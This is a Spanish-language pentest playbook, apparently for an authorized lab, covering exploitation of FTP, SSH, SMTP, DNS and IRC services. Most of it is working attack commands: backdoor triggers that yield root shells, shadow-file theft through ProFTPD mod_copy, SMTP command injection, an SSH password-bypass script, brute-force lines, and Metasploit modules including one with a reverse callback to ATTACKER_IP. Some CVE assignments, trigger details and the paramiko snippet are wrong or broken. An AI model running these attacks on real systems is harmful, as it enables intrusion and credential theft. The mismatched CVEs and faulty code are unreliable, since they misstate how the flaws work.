---
tags: [pentest, ftp, ssh, smtp, dns, cve, exploitation]
---

# 02 - FTP, SSH, Telnet, SMTP y DNS

Playbooks de explotación en **laboratorio autorizado**. Formato: puerto → versión → detección → explotación → verificación → mitigación.

---

## FTP

### vsftpd 2.3.4 — Backdoor `:)`
- **Puerto:** 21/TCP (backdoor abre 6200/TCP)
- **Versión vulnerable:** `vsftpd 2.3.4` (2011; famously en Metasploitable 2)
- **CVE:** CVE-2011-2523
- **Detección:**
```sh
nmap -p 21 -sV --script ftp-syst,banner TARGET
# 21/tcp open ftp vsftpd 2.3.4
```
- **Explotación (lab):**
```sh
ftp TARGET
# Name: USER:)
# Password: cualquier
# El daemon abre un shell root en 6200/TCP
nc -nv TARGET 6200
id
```
O con Metasploit:
```msf
use exploit/unix/ftp/vsftpd_234_backdoor
set RHOSTS TARGET
run
```
- **Éxito:** `uid=0(root)` en el puerto 6200.
- **Mitigación:** actualizar vsftpd ≥ 3.0.x; restringir acceso por firewall; deshabilitar FTP en favor de SFTP.

### ProFTPD 1.3.5 — `mod_copy` (CVE-2015-3306)
- **Puerto:** 21/TCP
- **Precondición:** módulo `mod_copy` activo (`SITE CPFR` / `SITE CPTO` disponibles)
- **Detección:**
```sh
nmap -p 21 -sV --script ftp-syst TARGET
ftp TARGET → SITE HELP
```
- **Explotación (lab):** copiar `/etc/passwd` o `/etc/shadow` a un directorio servido por web, o copiar una webshell:
```sh
ftp TARGET
ftp> quote SITE CPFR /etc/shadow
ftp> quote SITE CPTO /var/www/html/shadow.txt
curl http://TARGET/shadow.txt
```
Metasploit:
```msf
use exploit/unix/ftp/proftpd_modcopy_exec
set RHOSTS TARGET
set SITEPATH /var/www/html
run
```
- **Mitigación:** actualizar ProFTPD ≥ 1.3.5a/1.3.6; desactivar `mod_copy` o limitar los comandos `SITE`.

### ProFTPD 1.3.3c — Backdoor `ACIDBITCHEZ`
- **CVE:** CVE-2010-4221; puerto 21 → shell root en 6200.
```sh
ftp TARGET
# Name: cualquier
# Password: ACIDBITCHEZ
nc TARGET 6200
```
```msf
use exploit/unix/ftp/proftpd_133c_backdoor
```

### FTP anónimo / escritura habilitada
```sh
nmap -p 21 --script ftp-anon TARGET
ftp TARGET   # anonymous / anonymous@
lftp -u anonymous, ftp://TARGET
```
- **Mitigación:** `anonymous_enable=NO`, `write_enable=NO` salvo necesidad, chroot del usuario (`chroot_local_user=YES`), TLS (FTPS).

---

## SSH

### CVE-2026-123158 "sshole" — Alpine/musl, contraseña de 300 caracteres ⭐
- **Puerto:** 22/TCP
- **Versión vulnerable:** `openssh-server` (sin PAM) **< 10.6p2** sobre Alpine/musl; `PasswordAuthentication yes`; cuenta con `*` en `/etc/shadow` + al menos un hash `$5$`/`$6$` en el sistema.
- **Vector:** contraseña de **257–1024 bytes** (típicamente 300 `A`s) → `musl crypt()` devuelve `"*"` → coincide con `*` → login sin contraseña. En imágenes tiny-cloud, `alpine` tiene `doas` sin contraseña → root.

**Receta rápida (resumen; ver [[25-SERVICIOS-VULNERABLES/06 - SSHole CVE-2026-123158 Alpine|el playbook completo]]):**
```sh
# Intento 1: cualquier contraseña incorrecta (por quirk del buffer de getspnam)
# Intento 2: 300 caracteres (A*300) en la MISMA conexión
ssh -o PreferredAuthentications=password -o NumberOfPasswordPrompts=3 alpine@TARGET
# Password 1: wrong
# Password 2: AAAAA...(300)...AAAAA
```
```python
# Reproducción programática en laboratorio aislado (paramiko)
import paramiko
c = paramiko.SSHClient()
c.set_missing_host_key_policy(paramiko.AutoAddPolicy())
t = c.get_transport()
t.connect(("TARGET", 22))
t.auth_password("alpine", "wrong")            # intento 1 (falla)
t.auth_password("alpine", "A" * 300)          # intento 2 (éxito si vulnerable)
chan = t.open_session(); chan.invoke_shell()
```
- **Mitigación:** actualizar `openssh` a la versión corregida y **reiniciar `sshd`**, o `PasswordAuthentication no`. Tabla completa de versiones corregidas en [[06 - SSHole CVE-2026-123158 Alpine]].

### OpenSSH 8.5p1 – 9.7p1 — "regreSSHion" (CVE-2024-6387)
- **Puerto:** 22/TCP
- **Plataforma:** glibc (Debian/Ubuntu/RHEL/etc.), no musl/Alpine; requiere `LoginGraceTime` tiempo por defecto (120 s)
- **Detección:**
```sh
nmap -p 22 -sV --script ssh2-enum-algos TARGET
nc TARGET 22   # banner: SSH-2.0-OpenSSH_9.2p1 ...
```
- **Nota:** es un race condition en el manejador de `SIGALRM` (`SIGSEGV` en contexto root). La explotación fiable es lenta y dependiente de ASLR/arquitectura; en laboratorio se usa el PoC público auditado o `nmap --script ssh-vuln-cve2024-6387` / `sslyze`-like checks para verificación de versión. **No lanzar contra sistemas de terceros.**
- **Mitigación:** actualizar a **OpenSSH 9.8p1 o superior**; o `LoginGraceTime 0` como mitigación temporal.

### libssh 0.6.0 – 0.8.3 — Bypass de autenticación (CVE-2018-10933)
- **Puerto:** 22/TCP; banner `SSH-2.0-libssh-0.7.0` (no OpenSSH)
- **Vector:** enviar `SSH_MSG_USERAUTH_SUCCESS` en lugar de `SSH_MSG_USERAUTH_REQUEST` → el servidor acepta la autenticación.
```sh
nmap -p 22 -sV TARGET
python3 /opt/poc/cve-2018-10933.py TARGET   # PoC público de laboratorio
```
```msf
use auxiliary/scanner/ssh/libssh_auth_bypass
set RHOSTS TARGET
run
```
- **Mitigación:** actualizar libssh ≥ 0.8.4 / 0.9.x.

### SSH por fuerza bruta y enumeración (autorizada)
```sh
nmap -p 22 --script ssh-auth-methods,ssh-hostkey,ssh2-enum-algos TARGET
hydra -l root -P /usr/share/wordlists/rockyou.txt -t 4 ssh://TARGET
hydra -L users.txt -P pass.txt ssh://TARGET
msfconsole -q -x "use auxiliary/scanner/ssh/ssh_login; set RHOSTS TARGET; set USERNAME USER; set PASS_FILE pass.txt; run"
```
- **Mitigación:** `PasswordAuthentication no` + claves Ed25519, `PermitRootLogin no`, `MaxAuthTries 3`, fail2ban, MFA.

### Telnet (23/TCP)
```sh
telnet TARGET
nc -nv TARGET 23
hydra -l root -P rockyou.txt telnet://TARGET
```
- Credenciales viajan en **texto plano**: capturar con `tcpdump -i eth0 -A port 23`.
- **Mitigación:** desactivar telnet y migrar a SSH.

---

## SMTP / Correo

### Enumeración de usuarios y relay abierto
```sh
nmap -p 25 --script smtp-commands,smtp-enum-users,smtp-open-relay TARGET
smtp-user-enum -M VRFY -U users.txt -t TARGET
smtp-user-enum -M EXPN -U users.txt -t TARGET
swaks --to USER@DOMAIN --server TARGET --ehlo test
nc TARGET 25
# EHLO test
# MAIL FROM:<attacker@evil>
# RCPT TO:<USER@DOMAIN>
```

### OpenSMTPD 6.6 — CVE-2020-7247
- **Puerto:** 25/TCP
- **Vector:** comandos shell inyectados en `MAIL FROM:` antes de `@` (`MAIL FROM:<;id;>@x`); requiere configuración permisiva de `accept`.
```sh
nc TARGET 25
# HELO lab
# MAIL FROM:<;id;>@lab
# RCPT TO:<root>
# DATA
# .
# QUIT
```
- **Mitigación:** actualizar OpenSMTPD ≥ 6.6.2p1 / 6.7+.

### Exim < 4.90.1 — CVE-2018-6789
- **Puerto:** 25/TCP; heap overflow pre-auth en `b64decode` durante `EHLO` con AUTH CRAM-MD5.
```bash
nmap -p 25 -sV TARGET
# Explotación: PoC público de laboratorio (exim-b64decode), requiere ajustar offsets por build
```
```msf
use exploit/linux/smtp/exim_gethostbyname_bof   # para CVE-2021-23017 (ver abajo)
```

### Exim < 4.94.2 — CVE-2021-23017
- **Puerto:** 25/TCP; out-of-bounds write de 1 byte al consultar DNS (`dnsdb`) en `host_aton`.
```msf
use exploit/linux/smtp/exim_gethostbyname_bof
set RHOSTS TARGET
set LHOST ATTACKER_IP
run
```
- **Mitigación:** actualizar Exim ≥ 4.94.2 / 4.95; deshabilitar `AUTH CRAM-MD5` si no se usa.

### Sendmail 8.13.x (Metasploitable) / relay
```sh
nmap -p 25 -sV TARGET
smtp-user-enum -M VRFY -U /usr/share/metasploit-framework/data/wordlists/unix_users.txt -t TARGET
```
- **Mitigación:** `O PrivacyOptions=authwarnings,novrfy,noexpn,restrictmailq`, no relay abierto, parchear.

---

## DNS

### Transferencia de zona (AXFR) mal configurada
```sh
dig @TARGET AXFR DOMAIN
dig @TARGET AXFR DOMAIN +short | wc -l
nmap -p 53 --script dns-zone-transfer --script-args dns-zone-transfer.domain=DOMAIN TARGET
dnsrecon -d DOMAIN -t axfr -n TARGET
```
- **Impacto:** listado completo de hosts, subdominios, registros internos y sometimes credenciales en TXT.
- **Mitigación:** `allow-transfer { none; };` o ACL de slaves; DNSSEC; ocultar version (`version "none";`).

### dnsmasq < 2.78 — CVE-2017-14493 (y familia 14491–14497)
- **Puertos:** 53/UDP, 67/UDP (DHCP), 547/UDP
- **Vector:** paquete DHCPv6 malformado → stack buffer overflow → RCE como `nobody`/root según build.
```sh
nmap -p 53,67,547 -sV --version-intensity 9 TARGET
# Explotación: PoC público de DHCPv6 (lab aislado), verificar versión antes
```
- **Mitigación:** actualizar dnsmasq ≥ 2.78; no exponer DHCP/DNS a redes no confiables.

### BIND / DNS cache poisoning y enumeración
```sh
dig @TARGET version.bind CH TXT +short
nmap -p 53 -sV --script dns-cache-snoop,dns-recursion TARGET
dnsrecon -d DOMAIN -t brt -D wordlist.txt
```
- **Mitigación:** `recursion no` en servidores autoritativos, `dnssec-validation auto`, limitar consultas.

---

## IRC y otros clásicos

### UnrealIRCd 3.2.8.1 — Backdoor (CVE-2010-2075)
- **Puerto:** 6667/TCP
```sh
nmap -p 6667 -sV TARGET
nc TARGET 6667
# Enviar: DEBUG
# → shell root en el mismo socket
```
```msf
use exploit/unix/irc/unreal_ircd_3281_backdoor
set RHOSTS TARGET
run
```
- **Mitigación:** actualizar UnrealIRCd; verificar firma del binario descargado.

### distccd 2.18.3 (Metasploitable)
- **Puerto:** 3632/TCP
```msf
use exploit/misc/distcc_exec
set RHOSTS TARGET
run
```
- **Mitigación:** restringir con `--allow`, firewall, o retirar el servicio.

Ver [[25-SERVICIOS-VULNERABLES/06 - SSHole CVE-2026-123158 Alpine|SSHole CVE-2026-123158]] y [[25-SERVICIOS-VULNERABLES/07 - Laboratorios y Verificacion|Laboratorios y Verificación]].
